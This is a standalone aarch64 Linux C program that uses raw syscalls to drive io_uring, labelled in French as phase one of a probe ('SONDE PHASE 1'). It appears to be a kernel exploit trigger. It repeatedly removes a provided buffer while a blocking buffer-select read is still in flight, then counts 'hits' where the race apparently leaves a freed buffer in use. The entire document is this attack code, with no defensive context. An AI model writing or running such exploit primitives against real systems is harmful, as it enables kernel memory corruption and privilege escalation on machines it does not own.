typedef unsigned long u64; typedef unsigned int u32; typedef unsigned short u16;
static inline long sys6(long n,long a,long b,long c,long d,long e,long f){register long x8 asm("x8")=n;register long x0 asm("x0")=a;register long x1 asm("x1")=b;register long x2 asm("x2")=c;register long x3 asm("x3")=d;register long x4 asm("x4")=e;register long x5 asm("x5")=f;asm volatile("svc 0":"=r"(x0):"r"(x8),"0"(x0),"r"(x1),"r"(x2),"r"(x3),"r"(x4),"r"(x5):"memory","cc");return x0;}
static void w(const char*s){long l=0;while(s[l])l++;sys6(64,1,(long)s,l,0,0,0);}
static void wn(long v){char b[24];int i=23;b[i--]='\n';if(!v)b[i--]='0';int neg=v<0;if(neg)v=-v;while(v){b[i--]='0'+v%10;v/=10;}if(neg)b[i--]='-';sys6(64,1,(long)(b+i+1),23-i,0,0,0);}
static char prm[128];
static char buf8k[8192];
static u32 *sq_tail,*sq_mask,*sq_arr,*cq_head,*cq_tail,*cq_mask;
static char *cqes,*sqebase;
static long ring;
static void sqe_fill(char*s,unsigned char op,int fd,u64 off,u64 addr,u32 len,int nr,int bgid,int flags,u64 ud){
 for(long i=0;i<64;i++)s[i]=0;
 s[0]=op; s[1]=flags;
 *(int*)(s+4)=fd;
 *(u64*)(s+8)=off;
 *(u64*)(s+16)=addr;
 *(u32*)(s+24)=len;
 *(u64*)(s+32)=ud;
 *(u16*)(s+40)=(u16)bgid;
 if(op==31||op==32){*(int*)(s+4)=nr;}
}
static char* next_sqe(void){
 u32 t=*sq_tail; u32 idx=t&*sq_mask;
 sq_arr[idx]=idx;
 *sq_tail=t+1;
 return sqebase+(u64)idx*64;
}
static long wait_ud(long want,int spin,u32*out,int*saw_other,u32*drain){
 if(saw_other)*saw_other=0;
 for(long k=0;k<spin;k++){
  u32 h=*cq_head,t=*cq_tail;
  if(h!=t){
   char*c=cqes+(u64)(h&*cq_mask)*16;
   u32 ud=*(u32*)c;
   out[0]=*(u32*)c; out[1]=*(u32*)(c+4); out[2]=*(u32*)(c+8); out[3]=*(u32*)(c+12);
   *cq_head=h+1;
   if((long)ud==want)return 0;
   if(drain){drain[0]=out[0];drain[1]=out[1];drain[2]=out[2];drain[3]=out[3];}
   if(saw_other)*saw_other=1;
   k=0;
  }
 }
 return -9999;
}
static int sub_enter(long n){return (int)sys6(426,ring,n,0,0,0,0);}
static int provide_one(void){
 sqe_fill(next_sqe(),31,1,0,(u64)buf8k,4096,1,1,0,0x21);
 if(sub_enter(1)<0)return -1;
 u32 cw[4];
 return wait_ud(0x21,30000000,cw,0,0);
}
void _start(){
 w("== SONDE PHASE 1 v12 - STRATEGIES AUTO ==\n");
 ring=sys6(425,8,(long)prm,0,0,0,0);
 w("[A] setup -> ");wn(ring);
 if(ring<0)sys6(93,1,0,0,0,0,0);
 long r1=sys6(222,0,4096,3,0x8001,ring,0);
 long r2=sys6(222,0,4096,3,0x8001,ring,0x10000000);
 w("[B] region=");wn(r1);w("  SQES=");wn(r2);
 if(r1<0||r2<0){w("[X] arret\n");sys6(93,1,0,0,0,0,0);}
 u32 st_off=*(u32*)(prm+44), sm_off=*(u32*)(prm+48), sa_off=*(u32*)(prm+64);
 u32 ch_off=*(u32*)(prm+80), ct_off=*(u32*)(prm+84), cm_off=*(u32*)(prm+88), ce_off=*(u32*)(prm+100);
 sq_tail=(u32*)(r1+st_off);
 sq_mask=(u32*)(r1+sm_off);
 sq_arr=(u32*)(r1+sa_off);
 cq_head=(u32*)(r1+ch_off);
 cq_tail=(u32*)(r1+ct_off);
 cq_mask=(u32*)(r1+cm_off);
 cqes=(char*)(r1+ce_off);
 sqebase=(char*)r2;
 w("[C] masques: SQ=");wn(*sq_mask);w(" CQ=");wn(*cq_mask);
 if(*sq_mask!=7||*cq_mask!=15){w("[X] masques inattendus\n");sys6(93,1,0,0,0,0,0);}
 int pf[2];
 sys6(59,(long)pf,0,0,0,0,0);
 int sv[2];
 long sp=sys6(198,1,1,0,(long)sv,0,0);
 w("[D] socketpair -> ");wn(sp);
 u32 cw[4],dw[4];
 int pick=-1; long failres[3]; failres[0]=0;failres[1]=0;failres[2]=0;
 for(int s=0;s<3;s++){
  unsigned char op = (s==0)?27:((s==1)?1:22);
  int fd = (s==0)?sv[0]:((s==1)?pf[0]:sv[0]);
  if(provide_one()<0)continue;
  sqe_fill(next_sqe(),op,fd,0,0,4096,0,1,8,0x22);
  sub_enter(1);
  int inflight=1;
  for(long k=0;k<3000000;k++){
   u32 h=*cq_head,t=*cq_tail;
   if(h!=t){
    char*c=cqes+(u64)(h&*cq_mask)*16;
    u32 ud=*(u32*)c;
    long res=*(int*)(c+8);
    *cq_head=h+1;
    if((long)ud==0x22){inflight=0;failres[s]=res;break;}
    k=0;
   }
  }
  w("[E] strategie ");wn(s);
  if(inflight){w(" : EN VOL (bloquante)\n");pick=s;break;}
  w(" : echouee res=");wn(failres[s]);
 }
 if(pick<0){w("[X] aucune strategie bloquante - arret\n");sys6(93,1,0,0,0,0,0);}
 unsigned char op = (pick==0)?27:((pick==1)?1:22);
 int fd = (pick==0)?sv[0]:((pick==1)?pf[0]:sv[0]);
 int ufd = (pick==0)?sv[1]:pf[1];
 w("[F] strategie retenue -> ");wn(pick);
 long hits=0,miss=0,errs=0;
 for(int it=0;it<20;it++){
  if(provide_one()<0){errs++;continue;}
  sqe_fill(next_sqe(),op,fd,0,0,4096,0,1,8,0x22);
  sub_enter(1);
  for(volatile int d=0;d<2000000;d++);
  sqe_fill(next_sqe(),32,1,0,0,0,1,1,0,0x23);
  sub_enter(1);
  int saw=0;
  long rr=wait_ud(0x23,30000000,cw,&saw,dw);
  char one='x';
  sys6(64,ufd,(long)&one,1,0,0,0);
  long rd=wait_ud(0x22,30000000,cw,0,0);
  long readres=-9999;
  if(saw)readres=(long)dw[2];
  else if(rd>=0)readres=(long)cw[2];
  if(rr<0){errs++;}
  else if(saw){miss++;}
  else{hits++;}
  if(rd<0&&!saw)errs++;
  w("    iter ");wn(it);
  w(saw?" : MISS":" : HIT");
  w(" remove_res=");wn(rr<0?rr:(long)cw[2]);
  w(" read_res=");wn(readres);
  w("\n");
 }
 w("[G] RESULTAT: strategie=");wn(pick);
 w("  hits=");wn(hits);
 w("  misses=");wn(miss);
 w("  erreurs=");wn(errs);
 w("== FIN ==\n");
 sys6(93,0,0,0,0,0,0);
}
